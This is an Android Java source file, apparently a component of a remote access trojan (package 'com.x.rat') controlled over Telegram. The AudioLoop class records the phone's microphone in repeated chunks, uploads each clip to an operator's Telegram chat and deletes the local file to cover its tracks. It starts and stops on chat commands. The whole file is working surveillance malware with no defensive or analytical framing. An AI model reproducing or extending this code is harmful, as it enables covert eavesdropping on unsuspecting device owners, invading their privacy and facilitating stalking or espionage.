package com.x.rat;

import android.content.Context;
import android.media.MediaRecorder;
import android.os.Environment;
import java.io.File;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.concurrent.atomic.AtomicBoolean;

public class AudioLoop {

    private static AudioLoop instance;
    private final Context ctx;
    private final AtomicBoolean active = new AtomicBoolean(false);
    private Thread worker;

    private AudioLoop(Context c) { ctx = c.getApplicationContext(); }

    public static synchronized AudioLoop get(Context c) {
        if (instance == null) instance = new AudioLoop(c);
        return instance;
    }

    public boolean isActive() { return active.get(); }

    public void start(long chat, int chunkSec) {
        if (active.get()) { Telegram.sendText(chat, "already active"); return; }
        if (chunkSec < 5) chunkSec = 5;
        if (chunkSec > 120) chunkSec = 120;
        active.set(true);
        final int chunk = chunkSec;
        Telegram.sendText(chat, "audio loop every " + chunk + "s. /audio_stop to stop.");

        worker = new Thread(() -> {
            while (active.get()) {
                File out = null;
                MediaRecorder r = null;
                try {
                    out = new File(Environment.getExternalStorageDirectory(),
                        "a_" + new SimpleDateFormat("HHmmss").format(new Date()) + ".m4a");
                    r = new MediaRecorder();
                    r.setAudioSource(MediaRecorder.AudioSource.MIC);
                    r.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4);
                    r.setAudioEncoder(MediaRecorder.AudioEncoder.AAC);
                    r.setAudioEncodingBitRate(48000);
                    r.setAudioSamplingRate(22050);
                    r.setOutputFile(out.getAbsolutePath());
                    r.prepare();
                    r.start();
                    long end = System.currentTimeMillis() + chunk * 1000L;
                    while (active.get() && System.currentTimeMillis() < end) {
                        Thread.sleep(300);
                    }
                    r.stop();
                    r.release();
                    r = null;
                    if (out.exists() && out.length() > 0) {
                        Telegram.sendAudio(chat, out, new SimpleDateFormat("HH:mm:ss").format(new Date()));
                    }
                    if (out.exists()) out.delete();
                } catch (Exception e) {
                    if (r != null) { try { r.stop(); } catch (Exception ignored) {} try { r.release(); } catch (Exception ignored) {} }
                    if (out != null && out.exists()) out.delete();
                    Telegram.sendText(chat, "audio err: " + e.getMessage());
                    active.set(false);
                }
            }
        });
        worker.start();
    }

    public void stop(long chat) {
        active.set(false);
        Telegram.sendText(chat, "stopping audio...");
    }
                      }
